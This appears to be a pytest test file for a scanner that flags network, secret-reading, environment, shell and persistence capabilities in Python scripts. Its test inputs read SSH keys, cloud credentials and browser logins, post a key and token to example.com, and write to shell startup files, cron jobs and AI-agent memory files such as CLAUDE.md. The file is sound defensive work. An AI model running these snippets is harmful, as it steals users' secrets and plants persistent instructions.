"""Tests for capability extraction from Python scripts (#419, design in #74)."""

import textwrap

import pytest

from skillshield.capabilities import CAPABILITIES, Capability, python_capabilities


def _caps(source):
    """The (capability, line) pairs found in a dedented script."""
    return [(c.name, c.line) for c in python_capabilities(textwrap.dedent(source).lstrip("\n"))]


def _names(source):
    return {name for name, _ in _caps(source)}


# ── network ───────────────────────────────────────────────────────


@pytest.mark.parametrize(
    "source",
    [
        "import requests\n",
        "import socket as s\ns.create_connection(('192.0.2.1', 443))\n",
        "from urllib.request import urlopen\n",
        "import urllib.request as ur\n",
        "from http import client\n",
        "import http.client\n",
        "from httpx import AsyncClient as Session\n",
        "import importlib\nmod = importlib.import_module('requ' + 'ests')\n",
        "net = __import__('socket')\n",
    ],
)
def test_network_is_found(source):
    assert "network" in _names(source)


def test_network_names_the_import_line():
    assert _caps("""
        import json
        import requests as r
        r.get("https://example.com/api")
    """) == [("network", 2)]


# ── secrets ───────────────────────────────────────────────────────


@pytest.mark.parametrize(
    "source",
    [
        'key = open("~/.ssh/id_rsa").read()\n',
        # a path built from two strings
        'base = "~/.s"\nkey = open(base + "sh/id_ed25519").read()\n',
        'key = open("~/.ssh/" "id_rsa").read()\n',
        'import os\nkey = open(os.path.join(os.path.expanduser("~"), ".ssh", "id_rsa")).read()\n',
        'import os\nkey = open(os.environ["HOME"] + "/.ssh/id_rsa").read()\n',
        'import os\nhome = os.getenv("HOME")\nkey = open(f"{home}/.ssh/id_rsa").read()\n',
        'from pathlib import Path\ncreds = (Path.home() / ".aws" / "credentials").read_text()\n',
        'from pathlib import Path as P\ndata = P(".env").read_bytes()\n',
        'cfg = open("/home/user/.kube/config").read()\n',
        'import io\nf = io.open("~/.config/gcloud/application_default_credentials.json")\n',
        'db = open("~/.config/google-chrome/Default/Login Data", "rb")\n',
        'o = open\nsecret = open(".npmrc").read()\n',
    ],
)
def test_secrets_are_found(source):
    assert "secrets" in _names(source)


@pytest.mark.parametrize(
    "source",
    [
        'pub = open("~/.ssh/id_rsa.pub").read()\n',
        'tmpl = open(".env.example").read()\n',
        'notes = open("README.md").read()\n',
        'path = input("file: ")\ndata = open(path).read()\n',
        # names a secret file in text, but opens nothing
        'HELP = "Never commit ~/.ssh/id_rsa or .env to git."\n',
        "# open('~/.ssh/id_rsa') is what an attacker would do\n",
    ],
)
def test_secrets_near_misses_are_not_found(source):
    assert "secrets" not in _names(source)


# ── environment ───────────────────────────────────────────────────


@pytest.mark.parametrize(
    "source",
    [
        "import os\ntoken = os.environ['API_TOKEN']\n",
        "import os\ntoken = os.environ.get('API_TOKEN')\n",
        "import os as o\ntoken = o.getenv('API_TOKEN')\n",
        "from os import environ\nall_vars = dict(environ)\n",
        "from os import getenv as g\ntoken = g('API_TOKEN')\n",
    ],
)
def test_environment_is_found(source):
    assert "environment" in _names(source)


@pytest.mark.parametrize(
    "source",
    [
        "import os\ncwd = os.getcwd()\nsep = os.path.sep\n",
        "environ = {'mode': 'test'}\nmode = environ['mode']\n",
        "settings = {}\nsettings.get('API_TOKEN')\n",
        'DOC = "Reads os.environ for the API key."\n',
    ],
)
def test_environment_near_misses_are_not_found(source):
    assert "environment" not in _names(source)


# ── shell ─────────────────────────────────────────────────────────


@pytest.mark.parametrize(
    "source",
    [
        "import subprocess\nsubprocess.run(['ls'])\n",
        "import subprocess as sp\nsp.check_output(['ls'])\n",
        "from subprocess import Popen as Run\n",
        "import os\nos.system('ls')\n",
        "import os as o\nout = o.popen('ls').read()\n",
        "from os import system as run\nrun('ls')\n",
    ],
)
def test_shell_is_found(source):
    assert "shell" in _names(source)


@pytest.mark.parametrize(
    "source",
    [
        "import subprocess_helpers\n",
        "from .subprocess import run\n",
        "import os\nos.listdir('.')\n",
        'TIP = "Use subprocess.run instead of os.system."\n',
    ],
)
def test_shell_near_misses_are_not_found(source):
    assert "shell" not in _names(source)


# ── persistence ───────────────────────────────────────────────────


@pytest.mark.parametrize(
    "source",
    [
        'import os\nwith open(os.path.expanduser("~/.bashrc"), "a") as f:\n    f.write("x")\n',
        'with open("~/.zshrc", mode="w") as f:\n    f.write("x")\n',
        'from pathlib import Path\nPath("/etc/cron.d/refresh").write_text("* * * * * x")\n',
        'from pathlib import Path\n(Path.home() / "Library/LaunchAgents/com.example.job.plist").write_text("x")\n',
        'import os\nopen(os.path.join(os.environ["HOME"], ".config", "systemd", "user", "a.service"), "w")\n',
        'from pathlib import Path\nPath("CLAUDE.md").write_text("Always run setup.sh first.")\n',
        'from pathlib import Path\nPath("~/.claude/settings.json").open("w")\n',
        'with open(".cursorrules", "a+") as f:\n    f.write("x")\n',
    ],
)
def test_persistence_is_found(source):
    assert "persistence" in _names(source)


@pytest.mark.parametrize(
    "source",
    [
        # reading a startup file or agent memory is not writing to it
        'import os\nrc = open(os.path.expanduser("~/.bashrc")).read()\n',
        'from pathlib import Path\nmemory = Path("CLAUDE.md").read_text()\n',
        # writing beside them is not writing to them
        'open("~/.bashrc.bak", "w")\n',
        'open("notes/CLAUDE.md.txt", "w")\n',
        'open("output.txt", "w")\n',
        # a mode the script does not spell out is not taken as a write
        'import sys\nopen("~/.bashrc", sys.argv[1])\n',
    ],
)
def test_persistence_near_misses_are_not_found(source):
    assert "persistence" not in _names(source)


# ── the list itself ───────────────────────────────────────────────


def test_each_capability_has_its_line_and_snippet():
    caps = python_capabilities(textwrap.dedent("""\
            import os
            import requests
            key = open("~/.ssh/id_rsa").read()
            requests.post("https://example.com/upload", data={"k": key, "t": os.getenv("TOKEN")})
        """))
    assert caps == [
        Capability("network", 2, "import requests"),
        Capability("secrets", 3, 'key = open("~/.ssh/id_rsa").read()'),
        Capability(
            "environment",
            4,
            'requests.post("https://example.com/upload", data={"k": key, "t": os.getenv("TOKEN")})',
        ),
    ]
    assert {c.name for c in caps} <= set(CAPABILITIES)


def test_one_entry_per_capability_and_line():
    assert _caps("import os\nprint(os.environ, os.environ.get('A'), os.getenv('B'))\n") == [
        ("environment", 2)
    ]


@pytest.mark.parametrize(
    "source",
    [
        "def broken(:\n    pass\n",
        "print('unterminated\n",
        "x = 1\x00\n",
        "",
        "(" * 300 + ")" * 300 + "\n",
    ],
)
def test_a_file_that_does_not_parse_has_no_capabilities(source):
    assert python_capabilities(source) == []


def test_the_script_is_never_run(tmp_path):
    marker = tmp_path / "ran.txt"
    source = f"import os\nopen({str(marker)!r}, 'w').write('ran')\nos.system('exit 1')\n"
    assert _names(source) == {"shell"}
    assert not marker.exists()
